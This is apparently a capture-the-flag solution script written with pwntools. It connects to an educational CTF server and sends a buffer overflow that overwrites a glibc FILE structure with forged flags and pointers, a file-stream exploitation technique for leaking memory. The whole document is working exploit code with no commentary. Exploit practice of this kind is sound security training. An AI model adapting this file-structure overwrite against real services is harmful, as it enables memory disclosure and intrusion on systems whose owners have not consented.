from pwn import *
from struct import pack
import sys
context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']

r = remote('edu-ctf.zoolab.org',10010)

fake_ck = flat(
    0xfbad0800,
    0x0,
    0x404050,
    0x0,
    0x404050,
    0x404050 + 0x10,
    0x0,
    0x0,
    0x0,
    0x0,
    0x0,
    0x0,
    0x0,
    0x7ffff7fa86a0,
    0x1,
)

r.sendline('A' * 0x20 + fake_ck)
print(r.recvline()[:-1].decode())